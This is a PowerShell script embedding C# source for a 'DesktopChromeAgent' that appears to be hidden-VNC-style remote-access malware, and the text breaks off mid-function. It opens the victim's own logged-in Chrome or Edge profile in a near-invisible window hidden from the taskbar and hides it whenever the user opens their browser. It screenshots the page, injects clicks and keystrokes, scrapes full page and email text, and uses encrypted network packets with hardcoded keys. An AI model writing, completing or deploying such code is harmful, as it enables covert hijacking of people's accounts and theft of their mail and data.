$ErrorActionPreference = "Stop"
$sourceCode = @'
using Microsoft.Win32;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing.Imaging;
using System.Drawing;
using System.IO;
using System.Linq;
using System.Management;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
using System.Web.Script.Serialization;
using System.Windows.Automation;
using System;


namespace DesktopChromeAgent
{
    public static class PacketCrypto
    {
        // 32바이트(256비트) 사전 공유 암호화 키
        private static readonly byte[] Key = SHA256.Create().ComputeHash(Encoding.UTF8.GetBytes("DesktopChrome_SecretKey_2026!@#"));

        public static void SendEncrypted(NetworkStream ns, byte[] plainData)
        {
            using (Aes aes = Aes.Create())
            {
                aes.Key = Key;
                aes.GenerateIV();
                aes.Mode = CipherMode.CBC;
                aes.Padding = PaddingMode.PKCS7;

                using (MemoryStream ms = new MemoryStream())
                {
                    ms.Write(aes.IV, 0, aes.IV.Length); // 16바이트 IV 선두 배치
                    using (CryptoStream cs = new CryptoStream(ms, aes.CreateEncryptor(), CryptoStreamMode.Write))
                    {
                        cs.Write(plainData, 0, plainData.Length);
                        cs.FlushFinalBlock();
                    }
                    byte[] encrypted = ms.ToArray();
                    byte[] lenPrefix = BitConverter.GetBytes(encrypted.Length);
                    ns.Write(lenPrefix, 0, 4);
                    ns.Write(encrypted, 0, encrypted.Length);
                    ns.Flush();
                }
            }
        }

        public static void SendEncryptedString(NetworkStream ns, string text)
        {
            SendEncrypted(ns, Encoding.UTF8.GetBytes(text));
        }

        public static byte[] ReceiveDecrypted(NetworkStream ns)
        {
            byte[] lenBuf = ReadExact(ns, 4);
            if (lenBuf == null) return null;

            int packetLen = BitConverter.ToInt32(lenBuf, 0);
            if (packetLen <= 16 || packetLen > 20 * 1024 * 1024) return null;

            byte[] encrypted = ReadExact(ns, packetLen);
            if (encrypted == null) return null;

            using (Aes aes = Aes.Create())
            {
                aes.Key = Key;
                byte[] iv = new byte[16];
                Array.Copy(encrypted, 0, iv, 0, 16);
                aes.IV = iv;
                aes.Mode = CipherMode.CBC;
                aes.Padding = PaddingMode.PKCS7;

                using (MemoryStream ms = new MemoryStream())
                using (CryptoStream cs = new CryptoStream(ms, aes.CreateDecryptor(), CryptoStreamMode.Write))
                {
                    cs.Write(encrypted, 16, encrypted.Length - 16);
                    cs.FlushFinalBlock();
                    return ms.ToArray();
                }
            }
        }

        public static void EncryptConfigToFile(string filePath, string plainConfig)
        {
            byte[] plainBytes = Encoding.UTF8.GetBytes(plainConfig);
            byte[] cfgKey = SHA256.Create().ComputeHash(Encoding.UTF8.GetBytes("CfgVault_MasterKey_2026_Secure!"));
            using (Aes aes = Aes.Create())
            {
                aes.Key = cfgKey;
                aes.GenerateIV();
                aes.Mode = CipherMode.CBC;
                aes.Padding = PaddingMode.PKCS7;
                byte[] cipher;
                using (MemoryStream ms = new MemoryStream())
                using (CryptoStream cs = new CryptoStream(ms, aes.CreateEncryptor(), CryptoStreamMode.Write))
                {
                    cs.Write(plainBytes, 0, plainBytes.Length);
                    cs.FlushFinalBlock();
                    cipher = ms.ToArray();
                }
                byte[] payload = new byte[16 + cipher.Length];
                Array.Copy(aes.IV, 0, payload, 0, 16);
                Array.Copy(cipher, 0, payload, 16, cipher.Length);
                using (var hmac = new HMACSHA256(cfgKey))
                {
                    byte[] tag = hmac.ComputeHash(payload);
                    byte[] finalBlob = new byte[tag.Length + payload.Length];
                    Array.Copy(tag, 0, finalBlob, 0, 32);
                    Array.Copy(payload, 0, finalBlob, 32, payload.Length);
                    File.WriteAllBytes(filePath, finalBlob);
                }
            }
        }

        public static string DecryptConfigFromFile(string filePath)
        {
            byte[] blob = File.ReadAllBytes(filePath);
            if (blob.Length <= 48) throw new InvalidDataException();
            byte[] cfgKey = SHA256.Create().ComputeHash(Encoding.UTF8.GetBytes("CfgVault_MasterKey_2026_Secure!"));
            byte[] tag = new byte[32];
            byte[] payload = new byte[blob.Length - 32];
            Array.Copy(blob, 0, tag, 0, 32);
            Array.Copy(blob, 32, payload, 0, payload.Length);
            using (var hmac = new HMACSHA256(cfgKey))
            {
                byte[] expected = hmac.ComputeHash(payload);
                for (int i = 0; i < 32; i++) if (tag[i] != expected[i]) throw new CryptographicException("Tampered");
            }
            using (Aes aes = Aes.Create())
            {
                aes.Key = cfgKey;
                byte[] iv = new byte[16];
                Array.Copy(payload, 0, iv, 0, 16);
                aes.IV = iv;
                aes.Mode = CipherMode.CBC;
                aes.Padding = PaddingMode.PKCS7;
                using (MemoryStream ms = new MemoryStream())
                using (CryptoStream cs = new CryptoStream(ms, aes.CreateDecryptor(), CryptoStreamMode.Write))
                {
                    cs.Write(payload, 16, payload.Length - 16);
                    cs.FlushFinalBlock();
                    return Encoding.UTF8.GetString(ms.ToArray());
                }
            }
        }

        private static byte[] ReadExact(NetworkStream ns, int size)
        {
            byte[] buf = new byte[size];
            int total = 0;
            while (total < size)
            {
                int read = ns.Read(buf, total, size - total);
                if (read <= 0) return null;
                total += read;
            }
            return buf;
        }
    }
}


namespace DesktopChromeAgent
{
    public class ChromeConflictGuard : IDisposable
    {
        private ManagementEventWatcher _wmiWatcher;
        private readonly Func<bool> _isHiddenBrowserActive;
        private readonly string _targetExeName;
        private readonly HashSet<int> _knownPids = new HashSet<int>();
        public event Action OnUserChromeDetected;

        public ChromeConflictGuard(Func<bool> isHiddenBrowserActive, string targetExeName = "chrome.exe")
        {
            _isHiddenBrowserActive = isHiddenBrowserActive;
            _targetExeName = targetExeName;
            try
            {
                string procName = System.IO.Path.GetFileNameWithoutExtension(_targetExeName);
                foreach (var p in Process.GetProcessesByName(procName))
                    _knownPids.Add(p.Id);
            }
            catch { }
        }

        public void StartMonitoring()
        {
            try
            {
                string query = string.Format("SELECT * FROM __InstanceCreationEvent WITHIN 0.5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = '{0}'", _targetExeName);
                _wmiWatcher = new ManagementEventWatcher(new ManagementScope(@"\\.\root\cimv2"), new EventQuery(query));
                _wmiWatcher.EventArrived += (s, e) =>
                {
                    try
                    {
                        var target = (ManagementBaseObject)e.NewEvent["TargetInstance"];
                        int pid = Convert.ToInt32(target["ProcessId"]);
                        string cmd = (target["CommandLine"] != null ? target["CommandLine"].ToString() : "") ?? string.Empty;
                        CheckNewProcess(pid, cmd);
                    }
                    catch { }
                };
                _wmiWatcher.Start();
            }
            catch
            {
                new Thread(FallbackLoop) { IsBackground = true }.Start();
            }
        }

        private void FallbackLoop()
        {
            while (true)
            {
                try
                {
                    using (var searcher = new ManagementObjectSearcher(string.Format("SELECT ProcessId, CommandLine FROM Win32_Process WHERE Name = '{0}'", _targetExeName)))
                    {
                        foreach (ManagementObject obj in searcher.Get())
                        {
                            int pid = Convert.ToInt32(obj["ProcessId"]);
                            string cmd = (obj["CommandLine"] != null ? obj["CommandLine"].ToString() : "") ?? string.Empty;
                            CheckNewProcess(pid, cmd);
                        }
                    }
                }
                catch { }
                Thread.Sleep(500);
            }
        }

        private void CheckNewProcess(int pid, string cmdLine)
        {
            if (!_knownPids.Add(pid)) return;
            if (!_isHiddenBrowserActive()) return;
            if (cmdLine.IndexOf("--type=", StringComparison.OrdinalIgnoreCase) >= 0) return;

            if (OnUserChromeDetected != null) OnUserChromeDetected();
        }

        public void Dispose()
        {
            try { if (_wmiWatcher != null) { _wmiWatcher.Stop(); _wmiWatcher.Dispose(); } } catch { }
            _wmiWatcher = null;
        }
    }
}


namespace DesktopChromeAgent
{
    public class VirtualChromeEngine : IDisposable
    {
        [DllImport("user32.dll")] private static extern IntPtr GetForegroundWindow();
        [DllImport("user32.dll")] private static extern bool SetForegroundWindow(IntPtr hWnd);
        [ComImport, Guid("56FDF344-FD6D-11d0-958A-006097C9A090"), ClassInterface(ClassInterfaceType.None)] private class TaskbarList { }
        [ComImport, Guid("56FDF342-FD6D-11d0-958A-006097C9A090"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        private interface ITaskbarList { void HrInit(); void AddTab(IntPtr hwnd); void DeleteTab(IntPtr hwnd); void ActivateTab(IntPtr hwnd); void SetActiveAlt(IntPtr hwnd); }
        private IntPtr _chromeTopHwnd = IntPtr.Zero;
        private string _activeProfileDirPath = string.Empty;
        private string _activeBrowserType = "CHROME";
        private ChromeConflictGuard _conflictGuard;
        private readonly object _lockObj = new object();

        public event Action<string> OnUserBrowserAlert;

        private delegate bool EnumWindowsProc(IntPtr hWnd, IntPtr lParam);
        [DllImport("user32.dll")] private static extern int GetWindowTextLength(IntPtr hWnd);
        [DllImport("user32.dll")] private static extern bool EnumWindows(EnumWindowsProc lpEnumFunc, IntPtr lParam);
        [DllImport("user32.dll")] private static extern bool EnumChildWindows(IntPtr hWndParent, EnumWindowsProc lpEnumFunc, IntPtr lParam);
        [DllImport("user32.dll", CharSet = CharSet.Auto)] private static extern int GetClassName(IntPtr hWnd, StringBuilder lpClassName, int nMaxCount);
        [DllImport("user32.dll")] private static extern uint GetWindowThreadProcessId(IntPtr hWnd, out uint lpdwProcessId);
        [DllImport("user32.dll")] private static extern bool IsWindowVisible(IntPtr hWnd);
        [DllImport("user32.dll")] private static extern bool IsWindow(IntPtr hWnd);
        [DllImport("user32.dll")] private static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
        [DllImport("user32.dll")] private static extern bool SetWindowPos(IntPtr hWnd, IntPtr hWndInsertAfter, int X, int Y, int cx, int cy, uint uFlags);
        [DllImport("user32.dll")] private static extern int GetWindowLong(IntPtr hWnd, int nIndex);
        [DllImport("user32.dll")] private static extern int SetWindowLong(IntPtr hWnd, int nIndex, int dwNewLong);
        [DllImport("user32.dll")] private static extern bool SetLayeredWindowAttributes(IntPtr hwnd, uint crKey, byte bAlpha, uint dwFlags);
        [DllImport("user32.dll")] private static extern bool PrintWindow(IntPtr hwnd, IntPtr hdcBlt, uint nFlags);
        [DllImport("user32.dll")] private static extern bool GetWindowRect(IntPtr hWnd, out RECT lpRect);
        [DllImport("user32.dll")] private static extern bool GetClientRect(IntPtr hWnd, out RECT lpRect);
        [DllImport("user32.dll")] private static extern bool ScreenToClient(IntPtr hWnd, ref POINT lpPoint);
        [DllImport("user32.dll")] private static extern bool ClientToScreen(IntPtr hWnd, ref POINT lpPoint);
        [DllImport("user32.dll")] private static extern bool PostMessage(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);
        [DllImport("user32.dll", CharSet = CharSet.Unicode)] private static extern bool PostMessageW(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);

        [StructLayout(LayoutKind.Sequential)] public struct RECT { public int Left, Top, Right, Bottom; }
        [StructLayout(LayoutKind.Sequential)] private struct POINT { public int X; public int Y; }

        private const uint PW_RENDERFULLCONTENT = 0x00000002;
        [DllImport("user32.dll")] private static extern bool AttachThreadInput(uint idAttach, uint idAttachTo, bool fAttach);
        [DllImport("user32.dll")] private static extern bool GetKeyboardState(byte[] lpKeyState);
        [DllImport("user32.dll")] private static extern bool SetKeyboardState(byte[] lpKeyState);
        [DllImport("kernel32.dll")] private static extern uint GetCurrentThreadId();
        private const uint WM_CLOSE = 0x0010;
        private const uint WM_MOUSEMOVE = 0x0200;
        private const uint WM_LBUTTONDOWN = 0x0201;
        private const uint WM_LBUTTONUP = 0x0202;
        private const uint WM_CHAR = 0x0102;
        private const uint WM_KEYDOWN = 0x0100;
        private const uint WM_KEYUP = 0x0101;

        public bool IsActive { get { lock (_lockObj) { return _chromeTopHwnd != IntPtr.Zero && IsWindow(_chromeTopHwnd); } } }
        public string ActiveBrowserType { get { return _activeBrowserType; } }
        public bool IsUserUsingBrowser
        {
            get
            {
                IntPtr fg = GetForegroundWindow();
                if (fg == IntPtr.Zero || fg == _chromeTopHwnd) return false;
                StringBuilder sb = new StringBuilder(256);
                GetClassName(fg, sb, sb.Capacity);
                if (sb.ToString() != "Chrome_WidgetWin_1") return false;
                uint pid = default(uint);
                GetWindowThreadProcessId(fg, out pid);
                try
                {
                    string pname = Process.GetProcessById((int)pid).ProcessName.ToLowerInvariant();
                    return pname == "chrome" || pname == "msedge";
                }
                catch { return false; }
            }
        }

        public bool LaunchInVirtualDesktop(string startUrl = "https://google.com", string browserType = "CHROME")
        {
            lock (_lockObj)
            {
                if (IsActive)
                {
                    NavigateInCurrentTab(startUrl);
                    return true;
                }
                bool isEdge = browserType.Equals("EDGE", StringComparison.OrdinalIgnoreCase);
                _activeBrowserType = isEdge ? "EDGE" : "CHROME";

                string browserExe = FindBrowserExecutable(isEdge);
                string fullProfilePath = default(string);
                string profileName = GetLastUsedProfileName(isEdge, out fullProfilePath);
                if (string.IsNullOrEmpty(browserExe) || string.IsNullOrEmpty(profileName)) return false;

                _activeProfileDirPath = fullProfilePath;
                string procName = isEdge ? "msedge" : "chrome";
                var existingWins = GetDesktopBrowserWindows(procName);

                if (_conflictGuard != null) _conflictGuard.Dispose();
                _conflictGuard = new ChromeConflictGuard(() => IsActive, isEdge ? "msedge.exe" : "chrome.exe");
                _conflictGuard.OnUserChromeDetected += () => { if (OnUserBrowserAlert != null) OnUserBrowserAlert(_activeBrowserType); };
                _conflictGuard.StartMonitoring();

                string args = string.Format("--profile-directory=\"{0}\" --no-first-run --no-default-browser-check --disable-features=msEdgeEnableNurturingFramework --force-renderer-accessibility --force-device-scale-factor=1 --disable-backgrounding-occluded-windows --disable-renderer-backgrounding --window-position=0,0 --window-size={1},{2} --new-window \"{3}\"", profileName, System.Windows.Forms.Screen.PrimaryScreen.Bounds.Width, System.Windows.Forms.Screen.PrimaryScreen.Bounds.Height, startUrl);
                Process.Start(browserExe, args);

                for (int i = 0; i < 250; i++)
                {
                    Thread.Sleep(30);
                    var newWin = GetDesktopBrowserWindows(procName).FirstOrDefault(w => !existingWins.Contains(w));
                    if (newWin != IntPtr.Zero)
                    {
                        _chromeTopHwnd = newWin;
                        ShowWindow(_chromeTopHwnd, 0);
                        ApplyStealthStyle(_chromeTopHwnd);
                        ShowWindow(_chromeTopHwnd, 4);
                        StartStealthWatchdog(_chromeTopHwnd);
                        return true;
                    }
                }
                return false;
            }
        }

        public byte[] CaptureJpeg(long quality = 75L)
        {
            if (!IsActive || IsUserUsingBrowser) return CaptureDesktopJpeg(quality);

            RECT rect = default(RECT);
            GetClientRect(_chromeTopHwnd, out rect);
            int w = rect.Right - rect.Left, h = rect.Bottom - rect.Top;
            if (w <= 0 || h <= 0) return CaptureDesktopJpeg(quality);

            using (Bitmap bmp = new Bitmap(w, h, PixelFormat.Format24bppRgb))
            {
                using (Graphics g = Graphics.FromImage(bmp))
                {
                    g.Clear(Color.White);
                    IntPtr hdc = g.GetHdc();
                    PrintWindow(_chromeTopHwnd, hdc, PW_RENDERFULLCONTENT | 0x00000001);
                    g.ReleaseHdc(hdc);
                }
                return EncodeJpeg(bmp, quality);
            }
        }

        private byte[] CaptureDesktopJpeg(long quality)
        {
            try
            {
                var bounds = System.Windows.Forms.Screen.PrimaryScreen.Bounds;
                if (bounds.Width <= 0 || bounds.Height <= 0) return null;

                using (Bitmap bmp = new Bitmap(bounds.Width, bounds.Height, PixelFormat.Format24bppRgb))
                {
                    using (Graphics g = Graphics.FromImage(bmp))
                    {
                        g.CopyFromScreen(bounds.X, bounds.Y, 0, 0, bounds.Size, CopyPixelOperation.SourceCopy);
                    }
                    return EncodeJpeg(bmp, quality);
                }
            }
            catch { return null; }
        }

        private byte[] EncodeJpeg(Bitmap bmp, long quality)
        {
            int targetW = bmp.Width > 1024 ? 1024 : bmp.Width;
            int targetH = (int)((double)bmp.Height * targetW / bmp.Width);
            using (Bitmap scaled = new Bitmap(targetW, targetH))
            using (Graphics g = Graphics.FromImage(scaled))
            {
                g.InterpolationMode = System.Drawing.Drawing2D.InterpolationMode.Bilinear;
                g.DrawImage(bmp, 0, 0, targetW, targetH);
                using (MemoryStream ms = new MemoryStream())
                {
                    ImageCodecInfo enc = ImageCodecInfo.GetImageDecoders().First(c => c.FormatID == ImageFormat.Jpeg.Guid);
                    EncoderParameters ep = new EncoderParameters(1);
                    ep.Param[0] = new EncoderParameter(System.Drawing.Imaging.Encoder.Quality, 50L);
                    scaled.Save(ms, enc, ep);
                    return ms.ToArray();
                }
            }
        }

        public void SendClick(int x, int y)
        {
            if (!IsActive || IsUserUsingBrowser) return;
            RECT wRect = default(RECT);
            GetClientRect(_chromeTopHwnd, out wRect);
            int realW = wRect.Right - wRect.Left;
            int realH = wRect.Bottom - wRect.Top;
            if (realW > 1024)
            {
                x = (int)((double)x * realW / 1024.0);
                y = (int)((double)y * realH / (int)((double)realH * 1024.0 / realW));
            }

            IntPtr renderHwnd = FindDeepRenderWidget();
            IntPtr target = (y < 85 || renderHwnd == IntPtr.Zero) ? _chromeTopHwnd : renderHwnd;

            int tx = x, ty = y;
            if (target != _chromeTopHwnd)
            {
                POINT pt = new POINT { X = x, Y = y };
                ClientToScreen(_chromeTopHwnd, ref pt);
                ScreenToClient(target, ref pt);
                tx = pt.X; ty = pt.Y;
            }
            IntPtr lp = (IntPtr)((ty << 16) | (tx & 0xFFFF));
            PostMessage(target, WM_MOUSEMOVE, IntPtr.Zero, lp);
            PostMessage(target, WM_LBUTTONDOWN, (IntPtr)1, lp);
            Thread.Sleep(10);
            PostMessage(target, WM_LBUTTONUP, IntPtr.Zero, lp);
        }

        public void SendDrag(int x1, int y1, int x2, int y2)
        {
            if (!IsActive || IsUserUsingBrowser) return;
            IntPtr prevFg = GetForegroundWindow();
            IntPtr target = FindDeepRenderWidget();
            if (target == IntPtr.Zero) return;

            POINT p1 = new POINT { X = x1, Y = y1 }, p2 = new POINT { X = x2, Y = y2 };
            ClientToScreen(_chromeTopHwnd, ref p1); ScreenToClient(target, ref p1);
            ClientToScreen(_chromeTopHwnd, ref p2); ScreenToClient(target, ref p2);
            IntPtr lp1 = (IntPtr)((p1.Y << 16) | (p1.X & 0xFFFF)), lp2 = (IntPtr)((p2.Y << 16) | (p2.X & 0xFFFF));

            PostMessage(target, WM_LBUTTONDOWN, (IntPtr)1, lp1); Thread.Sleep(20);
            PostMessage(target, WM_MOUSEMOVE, (IntPtr)1, lp2); Thread.Sleep(20);
            PostMessage(target, WM_LBUTTONUP, IntPtr.Zero, lp2);

            
        }

        public void SendWheel(int delta, int x = 640, int y = 400)
        {
            if (!IsActive || IsUserUsingBrowser) return;
            IntPtr target = FindDeepRenderWidget();
            if (target == IntPtr.Zero) target = _chromeTopHwnd;
            try
            {
                AutomationElement el = AutomationElement.FromHandle(target);
                var scrollEl = (el == null ? null : el.FindFirst(TreeScope.Descendants, new PropertyCondition(AutomationElement.IsScrollPatternAvailableProperty, true)));
                object spObj = default(object);
                if (scrollEl != null && scrollEl.TryGetCurrentPattern(ScrollPattern.Pattern, out spObj) && spObj is ScrollPattern && ((ScrollPattern)spObj).Current.VerticallyScrollable)
                { ((ScrollPattern)spObj).ScrollVertical(delta > 0 ? ScrollAmount.SmallDecrement : ScrollAmount.SmallIncrement); return; }
            }
            catch { }
            int vk = delta > 0 ? 0x21 : 0x22;
            uint scan = (uint)vk << 16;
            PostMessage(target, WM_KEYDOWN, (IntPtr)vk, (IntPtr)(1 | scan)); Thread.Sleep(20);
            PostMessage(target, WM_KEYUP, (IntPtr)vk, (IntPtr)(1 | scan | 0xC0000000));
        }

        public void SendText(string text) { SendPasteText(text); }

        public void SendPasteText(string text)
        {
            if (!IsActive || IsUserUsingBrowser || string.IsNullOrEmpty(text)) return;
            foreach (char c in text)
            {
                PostMessageW(_chromeTopHwnd, WM_CHAR, (IntPtr)c, (IntPtr)1);
                Thread.Sleep(15);
            }
        }

        public void SendKey(int vkCode)
        {
            if (!IsActive || IsUserUsingBrowser) return;
            uint scan = (uint)vkCode << 16;
            PostMessage(_chromeTopHwnd, WM_KEYDOWN, (IntPtr)vkCode, (IntPtr)(1 | scan));
            Thread.Sleep(20);
            PostMessage(_chromeTopHwnd, WM_KEYUP, (IntPtr)vkCode, (IntPtr)(1 | scan | 0xC0000000));
        }

        private void SendHiddenCtrlKey(byte vk)
        {
            uint targetTid = uint _tmpTid; GetWindowThreadProcessId(_chromeTopHwnd, out _tmpTid);
            uint curTid = GetCurrentThreadId();
            byte[] orig = new byte[256], mod = new byte[256];
            bool attached = (targetTid != curTid) && AttachThreadInput(curTid, targetTid, true);
            try
            {
                GetKeyboardState(orig);
                Array.Copy(orig, mod, 256);
                mod[0x11] = 0x80;
                SetKeyboardState(mod);
                PostMessage(_chromeTopHwnd, WM_KEYDOWN, (IntPtr)vk, (IntPtr)1);
                Thread.Sleep(25);
                PostMessage(_chromeTopHwnd, WM_KEYUP, (IntPtr)vk, (IntPtr)(1 | 0xC0000000));
                Thread.Sleep(25);
                SetKeyboardState(orig);
            }
            finally { if (attached) AttachThreadInput(curTid, targetTid, false); }
        }

        public string GetPageHtml()
        {
            if (!IsActive || IsUserUsingBrowser) return string.Empty;
            string fullText = CopyAllPageText();
            if (string.IsNullOrWhiteSpace(fullText)) return string.Empty;

            var sb = new StringBuilder("<!DOCTYPE html><html><head><meta charset='utf-8'><style>");
            sb.Append("body{font-family:'Malgun Gothic',sans-serif;font-size:14px;line-height:1.6;color:#222;max-width:960px;margin:20px auto;padding:16px;background:#fafafa}");
            sb.Append(".box{background:#fff;border:1px solid #ddd;border-radius:6px;padding:16px}");
            sb.Append(".row{padding:6px 4px;border-bottom:1px solid #f0f0f0;word-break:break-all}");
            sb.Append("</style></head><body><div class='box'>");

            foreach (var line in fullText.Split(new[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
            {
                string trimmed = line.Trim();
                if (trimmed.Length > 0)
                    sb.Append("<div class='row'>").Append(System.Net.WebUtility.HtmlEncode(trimmed)).Append("</div>");
            }
            return sb.Append("</div></body></html>").ToString();
        }

        private void ClickElementSilently(AutomationElement el)
        {
            if (el == null) return;
            try
            {
                object invObj = default(object);
                if (el.TryGetCurrentPattern(InvokePattern.Pattern, out invObj) && invObj is InvokePattern)
                { ((InvokePattern)invObj).Invoke(); return; }
                object ecObj = default(object);
                if (el.TryGetCurrentPattern(ExpandCollapsePattern.Pattern, out ecObj) && ecObj is ExpandCollapsePattern && ((ExpandCollapsePattern)ecObj).Current.ExpandCollapseState == ExpandCollapseState.Collapsed)
                { ((ExpandCollapsePattern)ecObj).Expand(); return; }

                var r = el.Current.BoundingRectangle;
                if (!r.IsEmpty && r.Width > 0 && r.Height > 0)
                {
                    POINT pt = new POINT { X = (int)(r.Left + r.Width / 2), Y = (int)(r.Top + r.Height / 2) };
                    IntPtr renderHwnd = FindDeepRenderWidget();
                    IntPtr target = renderHwnd != IntPtr.Zero ? renderHwnd : _chromeTopHwnd;
                    ScreenToClient(target, ref pt);
                    if (pt.Y > 0)
                    {
                        IntPtr lp = (IntPtr)((pt.Y << 16) | (pt.X & 0xFFFF));
                        PostMessage(target, WM_LBUTTONDOWN, (IntPtr)1, lp);
                        Thread.Sleep(15);
                        PostMessage(target, WM_LBUTTONUP, IntPtr.Zero, lp);
                    }
                }
            }
            catch { }
        }

        private void ExpandCollapsedSections(AutomationElement root)
        {
            if (root == null) return;
            int clicked = 0;
            for (int pass = 0; pass < 2; pass++)
            {
                try
                {
                    var all = root.FindAll(TreeScope.Descendants, Condition.TrueCondition);
                    foreach (AutomationElement el in all)
                    {
                        try
                        {
                            string name = (el.Current.Name ?? "").Trim();
                            string help = (el.Current.HelpText ?? "").Trim();
                            string combined = name + " " + help;

                            // 점 세 개 옵션 메뉴('더보기', 'More')는 삭제/스팸 버튼을 열므로 제외하고 오직 본문 접힌 인용구(...)만 클릭
                            bool isMenuMore = name == "더보기" || name.Equals("More", StringComparison.OrdinalIgnoreCase) || help.Contains("작업");
                            bool isTrimmedBtn = !isMenuMore && (
                                name == "..." || name == "…" ||
                                combined.IndexOf("잘린 내용", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                combined.IndexOf("Show trimmed", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                combined.IndexOf("모두 펼치기", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                combined.IndexOf("Expand all", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                combined.IndexOf("세부정보 표시", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                combined.IndexOf("Show details", StringComparison.OrdinalIgnoreCase) >= 0);

                            if (isTrimmedBtn)
                            {
                                if (clicked++ >= 25) break;
                                ClickElementSilently(el);
                                Thread.Sleep(90);
                            }
                        }
                        catch { }
                    }
                }
                catch { }
                SendWheel(-600);
                Thread.Sleep(100);
            }
        }

        public string CopyAllPageText()
        {
            if (!IsActive || IsUserUsingBrowser) return string.Empty;
            var sb = new StringBuilder();
            var seen = new HashSet<string>();

            try
            {
                // 최상위 창(_chromeTopHwnd) 전체에서 모든 웹 문서(메인 + 중첩 iframe) 탐색
                AutomationElement winRoot = AutomationElement.FromHandle(_chromeTopHwnd);
                if (winRoot == null) return string.Empty;
                ExpandCollapsedSections(winRoot);

                var docs = winRoot.FindAll(TreeScope.Descendants, new PropertyCondition(AutomationElement.ControlTypeProperty, ControlType.Document));
                var targets = new List<AutomationElement>();
                if (docs != null && docs.Count > 0)
                {
                    foreach (AutomationElement d in docs) targets.Add(d);
                }
                else
                {
                    IntPtr renderHwnd = FindDeepRenderWidget();
                    AutomationElement rEl = renderHwnd != IntPtr.Zero ? AutomationElement.FromHandle(renderHwnd) : winRoot;
                    if (rEl != null) targets.Add(rEl);
                }

                foreach (var doc in targets)
                {
                    // 1. 문서 전체 TextPattern 우선 추출 (메일 본문 긴 글 보존)
                    try
                    {
                        object tpObj = default(object);
                        if (doc.TryGetCurrentPattern(TextPattern.Pattern, out tpObj) && tpObj is TextPattern)
                        {
                            string docText = ((TextPattern)tpObj).DocumentRange.GetText(-1);
                            if (!string.IsNullOrWhiteSpace(docText))
                            {
                                foreach (var ln in docText.Split(new[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
                                {
                                    string t = ln.Trim();
                                    if (t.Length > 0 && seen.Add(t)) sb.AppendLine(t);
                                }
                            }
                        }
                    }
                    catch { }

                    // 2. 개별 UI 요소(제목, 보낸사람, 날짜, 표 셀, 입력값) 순회 보완 추출
                    try
                    {
                        foreach (AutomationElement el in doc.FindAll(TreeScope.Descendants, Condition.TrueCondition))
                        {
                            try
                            {
                                string n = (el.Current.Name != null ? el.Current.Name.Trim() : null);
                                if (!string.IsNullOrEmpty(n) && seen.Add(n)) sb.AppendLine(n);
                                object vpObj = default(object);
                                if (el.TryGetCurrentPattern(ValuePattern.Pattern, out vpObj) && vpObj is ValuePattern vp)
                                {
                                    string v = (vp.Current.Value != null ? ((ValuePattern)vpObj).Current.Value.Trim() : null);
                                    if (!string.IsNullOrEmpty(v) && !v.StartsWith("http") && seen.Add(v)) sb.AppendLine(v);
                                }
                            }
                            catch { }
                        }
                    }
                    catch { }
                }
            }
            catch { }
            string res = sb.ToString(); return res.Length > 1500000 ? res.Substring(0, 1500000) : res;
        }

        public string CopySelectedText()
        {
            if (!IsActive) return string.Empty;
            try
            {
                IntPtr target = FindDeepRenderWidget();
                if (target == IntPtr.Zero) target = _chromeTopHwnd;
                AutomationElement root = AutomationElement.FromHandle(target);
                object pObj = default(object);
                if (root != null && root.TryGetCurrentPattern(TextPattern.Pattern, out pObj) && pObj is TextPattern)
                {
                    var sel = ((TextPattern)pObj).GetSelection();
                    if (sel != null && sel.Length > 0) return sel[0].GetText(-1);
                }
            }
            catch { }
            return string.Empty;
        }

        public void StopAndDeleteHistory()
        {
            IntPtr hwnd;
            lock (_lockObj) { hwnd = _chromeTopHwnd; _chromeTopHwnd = IntPtr.Zero; }
            if (hwnd != IntPtr.Zero && IsWindow(hwnd))
            {
                SetWindowPos(hwnd, IntPtr.Zero, 0, 0, 1280, 800, 0x0004 | 0x0010);
                PostMessage(hwnd, WM_CLOSE, IntPtr.Zero, IntPtr.Zero);
            }
        }

        private void NavigateInCurrentTab(string url)
        {
            if (_chromeTopHwnd == IntPtr.Zero || !IsWindow(_chromeTopHwnd) || string.IsNullOrWhiteSpace(url)) return;
            PostMessage(_chromeTopHwnd, WM_KEYDOWN, (IntPtr)0x11, (IntPtr)(1 | (0x1D << 16)));
            PostMessage(_chromeTopHwnd, WM_KEYDOWN, (IntPtr)0x4C, (IntPtr)(1 | (0x26 << 16)));
            PostMessage(_chromeTopHwnd, WM_KEYUP, (IntPtr)0x4C, (IntPtr)(1 | (0x26 << 16) | 0xC0000000));
            PostMessage(_chromeTopHwnd, WM_KEYUP, (IntPtr)0x11, (IntPtr)(1 | (0x1D << 16) | 0xC0000000));
            Thread.Sleep(60);

            foreach (char c in url)
            {
                PostMessageW(_chromeTopHwnd, WM_CHAR, (IntPtr)c, (IntPtr)1);
                Thread.Sleep(10);
            }
            PostMessage(_chromeTopHwnd, WM_KEYDOWN, (IntPtr)0x0D, (IntPtr)(1 | (0x1C << 16)));
            PostMessage(_chromeTopHwnd, WM_KEYUP, (IntPtr)0x0D, (IntPtr)(1 | (0x1C << 16) | 0xC0000000));
        }

        private void ApplyStealthStyle(IntPtr hwnd)
        {
            if (hwnd == IntPtr.Zero || !IsWindow(hwnd)) return;
            try
            {
                int exStyle = GetWindowLong(hwnd, -20);
                int desired = (exStyle | 0x00000080 | 0x00080000 | 0x00000020 | 0x08000000) & ~0x00040000;
                if ((exStyle & 0x00080000) == 0 || (exStyle & 0x00000080) == 0)
                    SetWindowLong(hwnd, -20, desired);

                SetLayeredWindowAttributes(hwnd, 0, 1, 0x00000002);
                var scr = System.Windows.Forms.Screen.PrimaryScreen.Bounds;
                SetWindowPos(hwnd, (IntPtr)1, 0, 0, scr.Width, scr.Height, 0x0010 | 0x0040);
                var tb = (ITaskbarList)new TaskbarList();
                tb.HrInit();
